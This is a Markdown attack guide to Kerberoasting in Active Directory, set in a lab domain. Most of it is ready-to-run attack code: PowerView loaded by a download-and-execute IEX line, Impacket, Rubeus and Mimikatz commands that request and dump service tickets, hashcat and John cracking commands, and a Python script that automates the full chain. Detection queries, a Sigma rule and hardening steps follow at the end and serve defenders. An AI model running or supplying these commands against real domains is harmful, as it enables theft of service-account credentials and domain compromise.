# Kerberoasting Attack Scenario

## Overview
Kerberoasting is a powerful attack technique that targets service accounts in Active Directory by requesting service tickets (TGS) and attempting to crack them offline to reveal plaintext passwords.

## Attack Methodology

### Prerequisites
- Valid domain user credentials (any user can perform kerberoasting)
- Network access to the domain controller
- Knowledge of service principal names (SPNs)

### Step 1: Reconnaissance - Discover Service Accounts

#### Using PowerView
```powershell
# Import PowerView
IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')

# Find all service accounts with SPNs
Get-DomainUser -SPN | Select-Object samaccountname, serviceprincipalname

# Get more detailed information
Get-DomainUser -SPN | Select-Object samaccountname, serviceprincipalname, pwdlastset, lastlogon
```

#### Using Impacket (from Kali Linux)
```bash
# Discover service accounts
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10

# Save to file for later use
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -outputfile spn_users.txt
```

#### Using Built-in AD PowerShell Module
```powershell
# Using AD module
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName, PasswordLastSet

# More detailed query
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties * | 
Select-Object Name, SamAccountName, ServicePrincipalName, PasswordLastSet, LastLogonDate, Enabled
```

### Step 2: Request Service Tickets

#### Using Rubeus (Recommended for Windows)
```cmd
# Request all available service tickets
Rubeus.exe kerberoast /outfile:kerberoast_hashes.txt

# Target specific service account
Rubeus.exe kerberoast /user:serviceaccount /outfile:specific_hash.txt

# Use alternative encryption if RC4 is disabled
Rubeus.exe kerberoast /aes /outfile:aes_hashes.txt
```

#### Using Impacket GetUserSPNs
```bash
# Request all service tickets
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -request

# Save hashes to file
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -request -outputfile kerberoast_hashes.txt

# Specify hash format for different crackers
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -request -format hashcat
GetUserSPNs.py adlab.local/user:password -dc-ip 192.168.1.10 -request -format john
```

#### Using PowerShell and PowerView
```powershell
# Request service tickets using PowerView
Get-DomainUser -SPN | Get-DomainSPNTicket -Format Hashcat

# Alternative method using PowerShell
Add-Type -AssemblyName System.IdentityModel
$spns = Get-DomainUser -SPN | Select-Object -ExpandProperty serviceprincipalname
foreach ($spn in $spns) {
    try {
        $ticket = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $spn
        $ticket | Export-Clixml "ticket_$($spn.Replace('/','_').Replace(':','_')).xml"
    }
    catch {
        Write-Warning "Failed to request ticket for $spn"
    }
}
```

### Step 3: Extract Tickets from Memory

#### Using Mimikatz
```cmd
# List all tickets in memory
mimikatz "sekurlsa::tickets /export"

# Extract specific service tickets
mimikatz "kerberos::list /export"

# Convert kirbi tickets to hashcat format
kirbi2hashcat.py ticket.kirbi
```

#### Using Rubeus
```cmd
# Dump all tickets from current session
Rubeus.exe dump

# Monitor for new tickets (useful for persistence)
Rubeus.exe monitor /interval:30
```

### Step 4: Crack the Hashes

#### Using Hashcat
```bash
# Crack RC4 encrypted tickets (most common)
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt

# Use rules for better coverage
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Crack AES256 tickets (if available)
hashcat -m 19700 aes_hashes.txt /usr/share/wordlists/rockyou.txt

# Show cracked passwords
hashcat -m 13100 kerberoast_hashes.txt --show
```

#### Using John the Ripper
```bash
# Convert to John format (if needed)
python /usr/share/john/kirbi2john.py ticket.kirbi > john_hash.txt

# Crack with John
john --wordlist=/usr/share/wordlists/rockyou.txt john_hash.txt

# Show cracked passwords
john --show john_hash.txt
```

## Attack Examples

### Example 1: Complete Kerberoasting with Rubeus
```cmd
# Step 1: Discover SPNs
Rubeus.exe kerberoast /stats

# Step 2: Request tickets for accounts with old passwords
Rubeus.exe kerberoast /ldapfilter:"pwdlastset<2023-01-01" /outfile:old_passwords.txt

# Step 3: Crack with hashcat
hashcat -m 13100 old_passwords.txt rockyou.txt -r best64.rule
```

### Example 2: Targeted Kerberoasting
```bash
# Reconnaissance phase
ldapsearch -x -h 192.168.1.10 -b "DC=adlab,DC=local" "(&(objectClass=user)(servicePrincipalName=*))" sAMAccountName servicePrincipalName

# Target specific high-value service
GetUserSPNs.py adlab.local/lowpriv:password -dc-ip 192.168.1.10 -request-user sqlservice

# Crack with custom wordlist
hashcat -m 13100 sqlservice_hash.txt /path/to/custom_passwords.txt
```

### Example 3: Automated Kerberoasting Script
```python
#!/usr/bin/env python3
import subprocess
import sys
import time

def run_kerberoast():
    """Automated kerberoasting with multiple tools"""
    
    # Parameters
    domain = "adlab.local"
    username = "user"
    password = "password"
    dc_ip = "192.168.1.10"
    
    print("[+] Starting automated kerberoasting...")
    
    # Step 1: Discover SPNs
    print("[+] Discovering service accounts...")
    spn_cmd = f"GetUserSPNs.py {domain}/{username}:{password} -dc-ip {dc_ip}"
    result = subprocess.run(spn_cmd.split(), capture_output=True, text=True)
    
    if "No entries found" in result.stdout:
        print("[-] No service accounts found")
        return
    
    print(f"[+] Found service accounts:\n{result.stdout}")
    
    # Step 2: Request tickets
    print("[+] Requesting service tickets...")
    request_cmd = f"GetUserSPNs.py {domain}/{username}:{password} -dc-ip {dc_ip} -request -outputfile kerberoast_hashes.txt"
    subprocess.run(request_cmd.split())
    
    # Step 3: Attempt to crack
    print("[+] Starting password cracking...")
    crack_cmd = "hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force"
    subprocess.run(crack_cmd.split())
    
    # Show results
    show_cmd = "hashcat -m 13100 kerberoast_hashes.txt --show"
    result = subprocess.run(show_cmd.split(), capture_output=True, text=True)
    
    if result.stdout:
        print(f"[+] Cracked passwords:\n{result.stdout}")
    else:
        print("[-] No passwords cracked with rockyou.txt")

if __name__ == "__main__":
    run_kerberoast()
```

## Detection Signatures

### Windows Event Log Detection
```powershell
# Monitor for TGS requests (Event ID 4769)
Get-WinEvent -FilterHashtable @{
    LogName='Security'
    ID=4769
    StartTime=(Get-Date).AddHours(-1)
} | Where-Object {
    $_.Properties[8].Value -eq '0x17'  # RC4 encryption
} | Group-Object {$_.Properties[0].Value} | Where-Object {$_.Count -gt 10}
```

### Splunk Detection Query
```spl
index=wineventlog EventCode=4769 Ticket_Encryption_Type=0x17
| stats count by Account_Name
| where count > 10
| sort - count
```

### Sigma Rule
```yaml
title: Kerberoasting Activity Detection
id: 12345678-1234-1234-1234-123456789012
description: Detects potential kerberoasting activity
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4769
    TicketEncryptionType: '0x17'
  condition: selection | count() by TargetUserName > 10
falsepositives:
  - Legacy applications using RC4
level: medium
tags:
  - attack.credential_access
  - attack.t1558.003
```

## Mitigation Strategies

### 1. Service Account Hardening
```powershell
# Implement Group Managed Service Accounts
New-ADServiceAccount -Name "WebAppGMSA" -DNSHostName "webapp.adlab.local" -PrincipalsAllowedToRetrieveManagedPassword "WebServers"

# Set long, complex passwords for service accounts
$password = -join ((33..126) | Get-Random -Count 25 | % {[char]$_})
Set-ADAccountPassword -Identity "ServiceAccount" -NewPassword (ConvertTo-SecureString $password -AsPlainText -Force)

# Remove unnecessary SPNs
Set-ADUser -Identity "ServiceAccount" -ServicePrincipalNames @{Remove="HTTP/oldserver.adlab.local"}
```

### 2. Monitoring Implementation
```powershell
# PowerShell script for continuous monitoring
$ScriptBlock = {
    Get-WinEvent -FilterHashtable @{LogName='Security'; ID=4769} -MaxEvents 100 |
    Where-Object {$_.Properties[8].Value -eq '0x17'} |
    Group-Object {$_.Properties[0].Value} |
    Where-Object {$_.Count -gt 5} |
    ForEach-Object {
        $alert = @{
            Timestamp = Get-Date
            Account = $_.Name
            RequestCount = $_.Count
            Severity = "High"
        }
        # Send alert to SIEM or security team
        Send-Alert $alert
    }
}

# Schedule the monitoring script
Register-ScheduledJob -Name "KerberoastingMonitor" -ScriptBlock $ScriptBlock -Trigger (New-JobTrigger -RepetitionInterval (New-TimeSpan -Minutes 5) -Once -At (Get-Date))
```

### 3. Network Segmentation
```bash
# Firewall rules to limit service access
# Allow only specific hosts to access services
iptables -A INPUT -p tcp --dport 1433 -s 192.168.10.0/24 -j ACCEPT
iptables -A INPUT -p tcp --dport 1433 -j DROP

# Monitor for unusual service connections
netstat -an | grep :1433 | awk '{print $5}' | cut -d: -f1 | sort | uniq -c
```

## Tools and Resources

### Offensive Tools
- **Rubeus**: Primary Windows Kerberos toolkit
- **Impacket**: Python-based AD attack tools
- **PowerView**: PowerShell AD reconnaissance
- **Mimikatz**: Credential extraction and manipulation
- **Hashcat**: Password cracking utility

### Defensive Tools
- **Windows Event Forwarding**: Centralized log collection
- **Sysmon**: Enhanced Windows logging
- **Splunk/ELK**: SIEM platforms for correlation
- **PowerShell logging**: Script execution monitoring
- **Honeypots**: Deception technology

### Detection Rules Repositories
- **Sigma**: Generic signature format
- **Elastic Detection Rules**: ELK-specific rules
- **Splunk Security Essentials**: Pre-built detections
- **Microsoft Sentinel**: Cloud-native SIEM rules

## References
1. [MITRE ATT&CK - T1558.003](https://attack.mitre.org/techniques/T1558/003/)
2. [Rubeus Documentation](https://github.com/GhostPack/Rubeus)
3. [Impacket GetUserSPNs](https://github.com/SecureAuthCorp/impacket)
4. [Hashcat Kerberos Modes](https://hashcat.net/wiki/doku.php?id=example_hashes)
5. [Microsoft Security: Detecting Kerberoasting](https://docs.microsoft.com/en-us/security/)
